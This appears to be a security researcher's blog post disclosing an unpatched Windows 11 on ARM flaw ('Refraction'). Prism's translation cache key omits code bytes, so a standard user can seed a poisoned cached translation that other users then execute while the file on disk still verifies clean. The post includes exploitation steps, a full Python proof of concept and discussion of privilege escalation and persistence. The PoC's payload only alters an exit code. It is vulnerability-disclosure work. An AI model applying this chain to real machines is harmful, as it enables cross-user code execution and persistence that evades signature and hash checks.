---
layout: blog
type: blog
title: "Refraction: Unprivileged cross-user code hijack 0-day in Windows 11 Prism's translation cache"
description: "On Windows on ARM, Prism's translation cache key hashes no code. A standard user can make the SYSTEM cache service persist their payload under a clean file's key, so every other user who runs that file executes it while the file on disk still hashes and verifies clean."
keywords: "Windows on ARM, Prism, XtaCache, binary translation, translation cache poisoning, x86 emulation, ARM64, 0-day, code execution, privilege escalation, Authenticode bypass, reverse engineering, Windows security"
author: "dwbruijn"
image: "/img/prism-refraction/banner.png"
date: 2026-12-17
published: true
labels:
  - 0-day
  - Windows
  - Vulnerability Research
  - Reverse Engineering
---

![Prism Refraction Banner](../img/prism-refraction/banner.png)

**Credits:** Me (dwbruijn), Daniel Cocinero (wax0n)

I rarely do this but this one is going public :)

**MSRC has been notified more than 60 days ago**

Daniel and I started looking at Prism, the x86/x64 emulator on Windows 11 on ARM, recently, and managed to find a 0-day in its persistent translation cache. A file can hash clean, verify against its vendor signature, scan clean, and still run malicious code. A standard user can plant that code for every other user on the machine without ever touching the cache directory.

We're dubbing it **Refraction**.

> **TL;DR:** Prism names each cached translation after a hash of the PE headers, the file's last-write time and its path. **Not one byte of code is in that hash.** Change a binary's code, keep its headers, put the timestamp back, run it once, and the SYSTEM service caches a translation of your code under the original file's key. Restore the original bytes. Every user who runs that file afterwards executes your code, while the file on disk stays byte-for-byte identical to the vendor's.

| | |
|---|---|
| **Status** | 0-day, unpatched. Reproduced on 17 Dec 2026 on Windows 11 24H2 build 26100.9457 (ARM64), non-elevated |
| **Component** | `XtaCache.exe` (LocalSystem) and `C:\Windows\XtaCache\*.jc` |
| **Class** | Cache poisoning through an incomplete cache key (CWE-345), shared across users (CWE-668) |
| **Attacker needs** | A standard user account, and write access to the target binary once. **No access to the cache, no admin** |
| **Affected** | x86 and x64 binaries running under Prism, including the CRC32C-checked x64 path |
| **CVSS 3.1** | 8.2 `AV:L/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:H`, 8.8 when the victim is a service or scheduled task (UI:N) |

## How Prism caches code

Translating x86 to ARM64 is expensive, so Prism keeps its output. The `XtaCache` service, running as LocalSystem, compiles translated code ahead of time and writes it to `C:\Windows\XtaCache` as `.jc` files. On the next launch, Prism loads the `.jc` instead of translating again.

That makes the `.jc` the code that actually runs. Whatever links a `.jc` to its source file is the only thing keeping the code you inspected and the code you execute the same. That link is broken.

## Prior work stopped at the ACL

Attacks on this cache aren't new. Koh Nakagawa (FFRI) showed in "Jack-in-the-Cache" (Black Hat EU 2020) and "Dirty Bin Cache" (Black Hat Asia 2023) that rewriting XTA cache files injects code into emulated processes.

**But all these techniques require admin privileges to succeed.**

They **write into `C:\Windows\XtaCache`** directly, and on current Windows 11 that directory grants standard users no access at all: admins get read and delete, and only the service's own SID can write. That's also why the class was never fixed, MSRC told FFRI it didn't meet the bar for a security update because of the administrator precondition.

Refraction gets around the ACL without touching it. **We don't write to the cache. We make the service write the poisoned entry for us.** Writing `.jc` files is its job, and it decides what to write by translating whatever file a user runs. If the file and its cache key disagree about what the code is, the service persists the attacker's version under a name that belongs to the benign one.

*Two ways into the cache: prior work hits the ACL, Refraction has the service write the entry through its own access*

![Prior work vs Refraction: getting a .jc into the cache](../img/prism-refraction/acl-bypass.png)

## Root cause: the key covers no code

We reversed the entry name out of `XtaCache.exe` and confirmed it against live entries. Each `.jc` is named:

*.jc naming*

```
<BASENAME>.<content key>.<path key>.<arch>.mp.<gen>.jc

content key = SHA-256( PE headers without ImageBase || LastWriteTime )[0:16]
path key    = SHA-256( UPCASE(NT path), UTF-16LE )[0:16]
```

The hashed region is `[0, e_lfanew+0x34)` for PE32 (`+0x30` for PE32+), skip ImageBase (so rebased copies share an entry), then the rest of the optional header up to `SizeOfOptionalHeader`, then the 8-byte `LastWriteTime` from `FILE_BASIC_INFORMATION`.

*What decides which .jc a file gets: headers, an attacker-settable timestamp and the path. Nothing that executes.*

![What the Prism cache key hashes](../img/prism-refraction/cache-key.png)

Two properties make the attack work:

- **The section table and every section's contents are outside the hash.** Code can change arbitrarily without changing the key.
- **`LastWriteTime` is not an integrity signal.** Any handle with `FILE_WRITE_ATTRIBUTES` can set it to anything with `SetFileTime`. A write bumps it, and the writer just puts it back.

The `.jc` stores no digest, size or timestamp of the source module. **The filename is the entire binding between the code on disk and the code that runs.**

Funnily enough, Prism gets this right in memory: self-modifying code was re-translated correctly in our testing even without a `FlushInstructionCache`. The persistent cache just has no equivalent check across launches.

The x64 translator (`xtajit64se`) does CRC32C its translations, but that doesn't help here: the service produces our poisoned entry itself, so its CRC is valid by construction.

## Exploitation

All we need is **a path we can write to, holding an x86 or x64 binary that someone else runs**. Call it `P`.

1. **Patch.** Overwrite code inside `P`'s sections with the payload, leave the PE headers byte-identical, and set `LastWriteTime` back to its original `T1`. The key is unchanged.
2. **Seed.** Run `P` once. Prism translates the payload, and `XtaCache` persists it as the `.jc` for `K = hash(headers, T1, path)`.
3. **Restore.** Write the original bytes back and reset `LastWriteTime` to `T1`. The file's SHA-256 and timestamp now match the vendor's exactly.
4. **Wait.** The next launch of `P` by any user hits `K` and executes the payload in that user's process.

*From step 3 on, the disk and the cache disagree*

![Refraction exploitation timeline](../img/prism-refraction/timeline.png)

Everything that inspects the file sees the original, everything that runs it gets the payload. In code, the whole chain is a few lines:

*The whole chain*

```python
# P: emulated x86/x64 binary at a path you can write, not yet run on this machine
orig = read(P); T1 = mtime(P)
write(P, patch_sections(orig))     # code changes, headers stay byte-identical
set_mtime(P, T1)                   # key(headers, T1, path) is unchanged
run(P)                             # XtaCache persists the payload's translation as K.jc
write(P, orig); set_mtime(P, T1)   # byte- and timestamp-identical to the original
# every later run of P, by any user, loads K.jc and executes the payload
```

There are two flavours depending on the target:

- **Never-run target, no trace on disk.** If `P` hasn't been run under emulation with its current timestamp, we seed under the original `T1` and the file ends up identical to the vendor's in bytes and timestamp. Fresh installs are the common case.
- **Already-cached target.** A benign entry for `T1` already exists, so we seed under a new `T2` and leave the restored file at `T2`. The bytes still match, the only tell is a last-write time that differs from the vendor's.

## Reproducing it

The PoC (provided below) builds two x64 executables that are identical except for one immediate: the benign build exits with `4000`, the payload with `5000`. Here's the run's result, non-elevated, on build 26100.9457:

*prism_stale_cache_poc.py --arch x64 (admin=False)*

```
[1] benign written (exits 4000) and deliberately NOT executed
    sha256       : 9a456ab2d36b33362c033243489ed19770844f353583b3805a90d41df2b2e382
    content key  : 2D3079407C7F8057D1AB11596065C643

[2] malicious written (exits 5000), mtime forced back to T1
    content key  : 2D3079407C7F8057D1AB11596065C643   (unchanged vs phase 1: OK)
    ran 10x, exit=5000  -> Prism is now caching a translation of THIS code

[3] benign bytes restored, mtime forced back to T1
    sha256 identical to phase 1 : True
    mtime  identical to phase 1 : True

[4] RESULT
    the program on disk computes : 4000
    what actually executed      : 5000
    >>> CONFIRMED: Prism executed code that is not present on disk.

[5] CONTROL: touch only the timestamp (code untouched)
    content key changes         : 2D30…C643 -> AE5B…B792  OK
    executed now                : 4000  OK
```

The control isolates the cause: changing only the timestamp changes the key, forces a fresh translation, and we're back to correct behaviour. The stale result also survives an `XtaCache` service restart, so it comes from the on-disk cache and not anything held in memory.

## Crossing users

The key has no user SID in it, so there is one cache for every account on the machine. **A translation seeded by one user is served to every other user who runs the same path.** We confirmed this end to end with two separate standard accounts, launching the victim with `CreateProcessWithLogonW`

| Run | Account | Path | Exit |
|---|---|---|---:|
| Seed (payload, then benign bytes restored) | User A, SID …-1016 | shared path | 5000 |
| Victim | User B, SID …-1017 | same shared path | **5000** |
| Control: byte-identical benign copy | User B, SID …-1017 | different path | 4000 |

The file at the shared path had the same SHA-256 as the benign control and the same cache key as the seeded payload. The only difference between User B's two runs is which cache entry the path resolves to.

## PoC

The PoC is a self-contained Python 3 script with no third-party dependencies. It doesn't touch any real application: it builds its own minimal executable from scratch, and the benign and payload builds differ only in the exit code they pass to `ExitProcess`, `4000` for benign and `5000` for the payload. An exit code of 5000 from a file whose bytes compute 4000 is the proof.

| | |
|---|---|
| **Runs as** | A standard user. Elevation is optional and only lets the script list and delete the cache entries it created |
| **Needs** | Windows 11 on ARM64 and Python 3 |
| **Run** | `python prism_stale_cache_poc.py` for x64, `--arch x86` for x86, `--keep` to leave the artifacts in place. If no entry gets seeded, retry with `--runs 20 --wait 40` |

**The test binary.** `build_x64` writes a PE32+ console executable byte by byte: `xor rax,rax`, then 120,000 copies of `add rax,1` so there's enough code for the ahead-of-time compiler to bother caching, then `mov ecx, <exit code>` and a call to `ExitProcess` through the import table. `build_x86` does the same for PE32 with 20,000 adds and `push <exit code>`. Both builds are the same length, so their headers are byte-identical and only one 4-byte immediate in `.text` differs.

**Key recomputation.** `content_key` and `path_key` recompute the service's cache key independently, in its own format (the first 16 digest bytes as four little-endian DWORDs). They're only there to show the key doesn't move, the attack itself never computes a key.

**The five phases in `main()`** match the output shown earlier:

1. Write the benign build, record its SHA-256 and last-write time `T1`, and **don't** run it (the no-trace variant).
2. Write the payload build, reset the last-write time to `T1` with `os.utime`, confirm the key is unchanged, then run it `--runs` times and sleep `--wait` seconds while `XtaCache` compiles and persists the translation.
3. Write the benign bytes back, reset to `T1` again, and check both SHA-256 and timestamp match phase 1 exactly.
4. Run it once. An exit code of 5000 means Prism executed the cached payload, not the bytes on disk.
5. Control: move only the timestamp forward 10 seconds. The key changes, the file gets translated again, and it exits 4000.

Cleanup deletes the test executable. Removing its cache entries needs an elevated prompt, since standard users have no access to `C:\Windows\XtaCache`.

*prism_stale_cache_poc.py*

```python
#!/usr/bin/env python3
"""
Prism / XtaCache stale-translation PoC  (Windows 11 ARM64 only)

Build a minimal test executable twice with identical headers and only one
immediate changed (so "benign" exits 4000 and "malicious" exits 5000), then:

  phase 1  write benign, record sha256 + LastWriteTime (T1), do NOT run it
  phase 2  write malicious, force LastWriteTime back to T1, run it -> Prism caches
           a translation of the MALICIOUS code under the key (headers, T1, path)
  phase 3  write the benign bytes back, force LastWriteTime back to T1
           -> file has now the same bytes and timestamp as the one in phase 1
  phase 4  run it. If it exits 5000, Prism executed code that is not on disk.
  phase 5  control: touch only the timestamp. The key changes, a new entry is made,
           and behaviour becomes correct again, isolating the cause.

Admin is NOT required for the attack itself; it is only used to list/clean the
cache directory, which is the point: no cache access is needed.

usage:
    python prism_stale_cache_poc.py                 # x64 (exercises the x64se CRC32C path)
    python prism_stale_cache_poc.py --arch x86
    python prism_stale_cache_poc.py --keep          # leave artifacts in place
"""

import argparse
import ctypes
import ctypes.wintypes as w
import glob
import hashlib
import os
import struct
import subprocess
import sys
import time

CACHE_DIR = r"C:\Windows\XtaCache"
BENIGN_EXIT = 4000
MALICIOUS_EXIT = 5000

# ---------------------------------------------------------------- PE builders
E_LFANEW = 0x80
FILE_ALIGN = 0x200
SECT_ALIGN = 0x1000
SECT_RVA = 0x1000
HDRSZ = 0x400


def _finish(hdr, body, nsec_vsize, size_of_image, code_len, blob_len,
            idt_rva, iat_rva, plus):
    """Fill the section header + data directories and concatenate."""
    nt = E_LFANEW
    oh = nt + 24
    dd = oh + (0x70 if plus else 0x60)
    struct.pack_into("<II", hdr, dd + 1 * 8, idt_rva, 40)                 # IMPORT
    struct.pack_into("<II", hdr, dd + 12 * 8, iat_rva, 16 if plus else 8)  # IAT

    st = oh + (0xF0 if plus else 0xE0)
    hdr[st:st + 8] = b".text\x00\x00\x00"
    struct.pack_into("<I", hdr, st + 8, nsec_vsize)
    struct.pack_into("<I", hdr, st + 12, SECT_RVA)
    struct.pack_into("<I", hdr, st + 16, len(body))
    struct.pack_into("<I", hdr, st + 20, HDRSZ)
    struct.pack_into("<I", hdr, st + 36, 0x60000020)       # CODE|EXECUTE|READ
    return bytes(hdr) + bytes(body)


def build_x64(exitcode, nadds=120000):
    """PE32+/AMD64 console exe: ExitProcess(exitcode). Only the imm32 varies."""
    code = bytearray()
    code += b"\x48\x31\xc0"                         # xor rax,rax
    code += b"\x48\x83\xc0\x01" * nadds             # add rax,1   (bulk -> real work to cache)
    code += b"\xb9" + struct.pack("<I", exitcode)   # mov ecx, exitcode
    call_at = len(code)
    code += b"\xff\x15\x00\x00\x00\x00"             # call qword [rip+disp32]
    code += b"\xcc"
    while len(code) % 16:
        code += b"\x90"

    idt_rva = SECT_RVA + len(code)
    oft_rva, iat_rva = idt_rva + 40, idt_rva + 56
    ibn_rva, dll_rva = iat_rva + 16, iat_rva + 32

    blob = bytearray()
    blob += struct.pack("<IIIII", oft_rva, 0, 0, dll_rva, iat_rva)
    blob += b"\x00" * 20
    blob += struct.pack("<QQ", ibn_rva, 0)
    blob += struct.pack("<QQ", ibn_rva, 0)
    ibn = struct.pack("<H", 0) + b"ExitProcess\x00"
    blob += ibn + b"\x00" * (16 - len(ibn))
    dll = b"kernel32.dll\x00"
    blob += dll + b"\x00" * ((4 - len(dll) % 4) % 4)

    struct.pack_into("<i", code, call_at + 2, iat_rva - (SECT_RVA + call_at + 6))

    sect = bytes(code) + bytes(blob)
    size_of_image = SECT_RVA + ((len(sect) + SECT_ALIGN - 1) // SECT_ALIGN) * SECT_ALIGN
    vsize = size_of_image - SECT_RVA
    body = bytearray(sect + b"\x00" * (vsize - len(sect)))
    body += b"\x00" * ((FILE_ALIGN - len(body) % FILE_ALIGN) % FILE_ALIGN)

    hdr = bytearray(HDRSZ)
    hdr[0:2] = b"MZ"
    struct.pack_into("<I", hdr, 0x3C, E_LFANEW)
    nt = E_LFANEW
    hdr[nt:nt + 4] = b"PE\x00\x00"
    struct.pack_into("<H", hdr, nt + 4, 0x8664)       # AMD64
    struct.pack_into("<H", hdr, nt + 6, 1)
    struct.pack_into("<H", hdr, nt + 20, 0xF0)
    struct.pack_into("<H", hdr, nt + 22, 0x0022)
    oh = nt + 24
    struct.pack_into("<H", hdr, oh + 0x00, 0x020B)    # PE32+
    struct.pack_into("<I", hdr, oh + 0x04, len(code))
    struct.pack_into("<I", hdr, oh + 0x08, len(blob))
    struct.pack_into("<I", hdr, oh + 0x10, SECT_RVA)  # entry point
    struct.pack_into("<I", hdr, oh + 0x14, SECT_RVA)
    struct.pack_into("<Q", hdr, oh + 0x18, 0x140000000)
    struct.pack_into("<I", hdr, oh + 0x20, SECT_ALIGN)
    struct.pack_into("<I", hdr, oh + 0x24, FILE_ALIGN)
    struct.pack_into("<H", hdr, oh + 0x28, 6)
    struct.pack_into("<H", hdr, oh + 0x30, 6)
    struct.pack_into("<I", hdr, oh + 0x38, size_of_image)
    struct.pack_into("<I", hdr, oh + 0x3C, HDRSZ)
    struct.pack_into("<H", hdr, oh + 0x44, 3)         # CONSOLE
    struct.pack_into("<H", hdr, oh + 0x46, 0x0100)    # NX_COMPAT, no ASLR
    struct.pack_into("<Q", hdr, oh + 0x48, 0x100000)
    struct.pack_into("<Q", hdr, oh + 0x50, 0x1000)
    struct.pack_into("<Q", hdr, oh + 0x58, 0x100000)
    struct.pack_into("<Q", hdr, oh + 0x60, 0x1000)
    struct.pack_into("<I", hdr, oh + 0x6C, 16)
    return _finish(hdr, body, vsize, size_of_image, len(code), len(blob),
                   idt_rva, iat_rva, True)


def build_x86(exitcode, nadds=20000):
    """PE32/i386 console exe: ExitProcess(exitcode). Only the imm32 varies."""
    code = bytearray()
    code += b"\x31\xc0"                             # xor eax,eax
    code += b"\x83\xc0\x01" * nadds                 # add eax,1
    code += b"\x68" + struct.pack("<I", exitcode)   # push exitcode
    call_at = len(code)
    code += b"\xff\x15\x00\x00\x00\x00"             # call dword [abs]
    code += b"\xcc"
    while len(code) % 16:
        code += b"\x90"

    idt_rva = SECT_RVA + len(code)
    oft_rva, iat_rva = idt_rva + 40, idt_rva + 48
    ibn_rva, dll_rva = iat_rva + 8, iat_rva + 24

    blob = bytearray()
    blob += struct.pack("<IIIII", oft_rva, 0, 0, dll_rva, iat_rva)
    blob += b"\x00" * 20
    blob += struct.pack("<II", ibn_rva, 0)
    blob += struct.pack("<II", ibn_rva, 0)
    ibn = struct.pack("<H", 0) + b"ExitProcess\x00"
    blob += ibn + b"\x00" * (16 - len(ibn))
    dll = b"kernel32.dll\x00"
    blob += dll + b"\x00" * ((4 - len(dll) % 4) % 4)

    # no relocations + no DYNAMIC_BASE -> loads at ImageBase, so absolute IAT works
    struct.pack_into("<I", code, call_at + 2, 0x400000 + iat_rva)

    sect = bytes(code) + bytes(blob)
    size_of_image = SECT_RVA + ((len(sect) + SECT_ALIGN - 1) // SECT_ALIGN) * SECT_ALIGN
    vsize = size_of_image - SECT_RVA
    body = bytearray(sect + b"\x00" * (vsize - len(sect)))
    body += b"\x00" * ((FILE_ALIGN - len(body) % FILE_ALIGN) % FILE_ALIGN)

    hdr = bytearray(HDRSZ)
    hdr[0:2] = b"MZ"
    struct.pack_into("<I", hdr, 0x3C, E_LFANEW)
    nt = E_LFANEW
    hdr[nt:nt + 4] = b"PE\x00\x00"
    struct.pack_into("<H", hdr, nt + 4, 0x014C)       # i386
    struct.pack_into("<H", hdr, nt + 6, 1)
    struct.pack_into("<H", hdr, nt + 20, 0xE0)
    struct.pack_into("<H", hdr, nt + 22, 0x0102)
    oh = nt + 24
    struct.pack_into("<H", hdr, oh + 0x00, 0x010B)    # PE32
    struct.pack_into("<I", hdr, oh + 0x04, len(code))
    struct.pack_into("<I", hdr, oh + 0x08, len(blob))
    struct.pack_into("<I", hdr, oh + 0x10, SECT_RVA)
    struct.pack_into("<I", hdr, oh + 0x14, SECT_RVA)
    struct.pack_into("<I", hdr, oh + 0x18, SECT_RVA)
    struct.pack_into("<I", hdr, oh + 0x1C, 0x400000)
    struct.pack_into("<I", hdr, oh + 0x20, SECT_ALIGN)
    struct.pack_into("<I", hdr, oh + 0x24, FILE_ALIGN)
    struct.pack_into("<H", hdr, oh + 0x28, 6)
    struct.pack_into("<H", hdr, oh + 0x30, 6)
    struct.pack_into("<I", hdr, oh + 0x38, size_of_image)
    struct.pack_into("<I", hdr, oh + 0x3C, HDRSZ)
    struct.pack_into("<H", hdr, oh + 0x44, 3)
    struct.pack_into("<H", hdr, oh + 0x46, 0x0000)    # no ASLR (fixed ImageBase)
    struct.pack_into("<I", hdr, oh + 0x48, 0x100000)
    struct.pack_into("<I", hdr, oh + 0x4C, 0x1000)
    struct.pack_into("<I", hdr, oh + 0x50, 0x100000)
    struct.pack_into("<I", hdr, oh + 0x54, 0x1000)
    struct.pack_into("<I", hdr, oh + 0x5C, 16)
    return _finish(hdr, body, vsize, size_of_image, len(code), len(blob),
                   idt_rva, iat_rva, False)


# ------------------------------------------------- independent key recomputation
def nt_path(path):
    """\\??\\C:\\x  ->  \\Device\\HarddiskVolumeN\\x  (what the service hashes)."""
    k32 = ctypes.WinDLL("kernel32")
    k32.QueryDosDeviceW.argtypes = [w.LPCWSTR, w.LPWSTR, w.DWORD]
    buf = ctypes.create_unicode_buffer(1024)
    drive = os.path.splitdrive(os.path.abspath(path))[0]
    if not k32.QueryDosDeviceW(drive, buf, 1024):
        raise OSError("QueryDosDevice(%s) failed" % drive)
    return buf.value + os.path.abspath(path)[len(drive):]


def _fmt(dig):
    """The service prints the first 16 digest bytes as 4 little-endian DWORDs."""
    return "".join("%08X" % struct.unpack_from("<I", dig, i)[0] for i in range(0, 16, 4))


def content_key(path):
    """SHA256(PE headers, minus ImageBase, || LastWriteTime)[:16]."""
    d = open(path, "rb").read()
    e_lfanew = struct.unpack_from("<I", d, 0x3C)[0]
    magic = struct.unpack_from("<H", d, e_lfanew + 0x18)[0]
    size_opt = struct.unpack_from("<H", d, e_lfanew + 0x14)[0]
    if magic == 0x10B:                      # PE32: 4-byte ImageBase at OptHdr+0x1C
        end1, resume = e_lfanew + 0x34, e_lfanew + 0x38
    elif magic == 0x20B:                    # PE32+: 8-byte ImageBase at OptHdr+0x18
        end1, resume = e_lfanew + 0x30, e_lfanew + 0x38
    else:
        raise ValueError("bad optional header magic 0x%X" % magic)
    h = hashlib.sha256()
    h.update(d[:end1])                                      # up to ImageBase
    h.update(d[resume:resume + size_opt - 0x20])            # ImageBase skipped
    ft = os.stat(path).st_mtime_ns // 100 + 116444736000000000
    h.update(struct.pack("<Q", ft))                         # LastWriteTime
    return _fmt(h.digest())

def path_key(path):
    """SHA256(uppercased NT path, UTF-16LE)[:16]."""
    return _fmt(hashlib.sha256(nt_path(path).upper().encode("utf-16-le")).digest())


# ------------------------------------------------------------------- utilities
def sha256(path):
    return hashlib.sha256(open(path, "rb").read()).hexdigest()


def is_admin():
    try:
        return ctypes.WinDLL("shell32").IsUserAnAdmin() != 0
    except Exception:
        return False


def cache_entries(exe):
    base = os.path.basename(exe).upper()
    try:
        return sorted(os.path.basename(p) for p in glob.glob(os.path.join(CACHE_DIR, base + ".*")))
    except OSError:
        return []


def run_many(exe, n):
    rc = None
    for _ in range(n):
        rc = subprocess.run([exe], capture_output=True).returncode
    return rc


def write_exe(exe, builder, exitcode):
    with open(exe, "wb") as f:
        f.write(builder(exitcode))


def set_mtime(exe, ns):
    os.utime(exe, ns=(ns, ns))


def ok(flag):
    return "OK" if flag else "** UNEXPECTED **"


# ------------------------------------------------------------------------ main
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--arch", choices=("x64", "x86"), default="x64")
    ap.add_argument("--runs", type=int, default=10, help="launches per phase")
    ap.add_argument("--wait", type=int, default=20, help="seconds to wait for AOT caching")
    ap.add_argument("--keep", action="store_true", help="leave the test exe and cache entries")
    args = ap.parse_args()

    if os.environ.get("PROCESSOR_ARCHITECTURE", "").upper() not in ("ARM64", "AMD64"):
        print("warning: this PoC requires Windows on ARM64 (Prism). Continuing anyway.")

    builder = build_x64 if args.arch == "x64" else build_x86
    outdir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "work")
    os.makedirs(outdir, exist_ok=True)
    exe = os.path.join(outdir, "prismpoc_%s.exe" % args.arch)

    admin = is_admin()
    print("=" * 74)
    print("Prism stale-translation PoC   arch=%s   admin=%s" % (args.arch, admin))
    print("target: %s" % exe)
    if not admin:
        print("note: not elevated -- cache listing is unavailable, but the attack")
        print("      itself needs no cache access, which is the point.")
    print("=" * 74)

    # -- phase 1 ------------------------------------------------------------
    write_exe(exe, builder, BENIGN_EXIT)
    T1 = os.stat(exe).st_mtime_ns
    benign_sha = sha256(exe)
    k_content, k_path = content_key(exe), path_key(exe)
    print("\n[1] benign written (exits %d) and deliberately NOT executed" % BENIGN_EXIT)
    print("    sha256       : %s" % benign_sha)
    print("    mtime_ns     : %d" % T1)
    print("    content key  : %s" % k_content)
    print("    path key     : %s" % k_path)
    print("    cache entries: %s" % (cache_entries(exe) or ("none" if admin else "n/a")))

    # -- phase 2 ------------------------------------------------------------
    write_exe(exe, builder, MALICIOUS_EXIT)
    set_mtime(exe, T1)                      # the write bumped mtime; force it back
    k2 = content_key(exe)
    print("\n[2] malicious written (exits %d), mtime forced back to T1" % MALICIOUS_EXIT)
    print("    sha256       : %s" % sha256(exe))
    print("    content key  : %s   (unchanged vs phase 1: %s)" % (k2, ok(k2 == k_content)))
    rc = run_many(exe, args.runs)
    print("    ran %dx, exit=%s  -> Prism is now caching a translation of THIS code"
          % (args.runs, rc))
    print("    waiting %ds for the AOT compiler..." % args.wait)
    time.sleep(args.wait)
    ents = cache_entries(exe)
    if admin:
        for e in ents:
            print("    cached: %s" % e)
        if not ents:
            print("    ** no cache entry appeared -- try --runs 20 --wait 40 **")

    # -- phase 3 ------------------------------------------------------------
    write_exe(exe, builder, BENIGN_EXIT)
    set_mtime(exe, T1)
    st = os.stat(exe)
    same_bytes = sha256(exe) == benign_sha
    same_time = st.st_mtime_ns == T1
    k3 = content_key(exe)
    print("\n[3] benign bytes restored, mtime forced back to T1")
    print("    sha256 identical to phase 1 : %s  %s" % (same_bytes, ok(same_bytes)))
    print("    mtime  identical to phase 1 : %s  %s" % (same_time, ok(same_time)))
    print("    content key                 : %s  (== seeded key: %s)" % (k3, ok(k3 == k2)))
    print("    -> nothing on disk distinguishes this from the clean original")

    # -- phase 4 ------------------------------------------------------------
    rc = subprocess.run([exe], capture_output=True).returncode
    print("\n[4] RESULT")
    print("    the program on disk computes : %d" % BENIGN_EXIT)
    print("    what actually executed      : %s" % rc)
    verdict = rc == MALICIOUS_EXIT
    if verdict:
        print("    >>> CONFIRMED: Prism executed code that is not present on disk.")
    elif rc == BENIGN_EXIT:
        print("    >>> not reproduced: the cache was not used (no entry seeded?).")
        print("        retry with --runs 20 --wait 40")
    else:
        print("    >>> inconclusive, unexpected exit %s" % rc)

    # -- phase 5: control ---------------------------------------------------
    print("\n[5] CONTROL: touch only the timestamp (code untouched)")
    set_mtime(exe, T1 + 10_000_000_000)
    k5 = content_key(exe)
    print("    content key changes         : %s -> %s  %s"
          % (k3, k5, ok(k5 != k3)))
    rc5 = run_many(exe, 3)
    print("    executed now                : %s  %s"
          % (rc5, ok(rc5 == BENIGN_EXIT)))
    print("    -> changing only the timestamp restores correct behaviour, which")
    print("       isolates the cause to the cache key rather than anything else.")

    # -- cleanup ------------------------------------------------------------
    if not args.keep:
        print("\n[cleanup]")
        removed = 0
        for e in cache_entries(exe):
            p = os.path.join(CACHE_DIR, e)
            try:
                subprocess.run(["cmd", "/c", "del", "/f", "/q", p], capture_output=True)
                removed += 1
            except Exception:
                pass
        print("    cache entries removed: %d%s" % (removed, "" if admin else " (needs admin)"))
        try:
            os.remove(exe)
            print("    removed %s" % exe)
        except OSError as e:
            print("    could not remove exe: %s" % e)
    else:
        print("\n[cleanup skipped: --keep]")

    return 0 if verdict else 1


if __name__ == "__main__":
    sys.exit(main())
```

## What this leads to

- **A signed file that runs unsigned code.** Authenticode, hash allowlists, AV/EDR file scans and known-good comparisons all look at the bytes on disk, which are the vendor's. We haven't specifically tested WDAC or AppLocker hash rules, but anything evaluating the on-disk image sees the clean file.
- **Cross-user code execution.** Any user who launches the poisoned path runs the payload with their own token.
- **Privilege escalation through weak-ACL apps.** Plenty of x86 apps install under `C:\ProgramData\<Vendor>` or `C:\<Vendor>` with `Users:(M)`. If an admin, service or scheduled task runs one of those, a standard user can seed a payload and leave the signed file in place. Normally a writable service binary gets caught by its signature check, here it still verifies. Same mechanism as the cross-user test, though we haven't separately demonstrated it against a SYSTEM service.
- **Persistence that survives cleanup.** Entries survive reboots and service restarts and are only evicted under capacity pressure. Hash the binary, verify its signature, restore it from a timestamp-preserving backup: all clean, payload still running.

Scope is Changed because the code runs under another principal's token, and complexity is Low because the chain is deterministic: no race, no memory-layout dependency, and it worked every time once the entry was seeded.

## Limits

- **Only translated code is affected:** x86 and x64. Native ARM64 never goes through the cache.
- **The no-trace variant needs a target that hasn't been cached with its current timestamp.**
- **Seeding runs the payload once in the attacker's own context**, since that's how the service gets it to translate.

## Conclusion

That's all, folks. Have a good one :)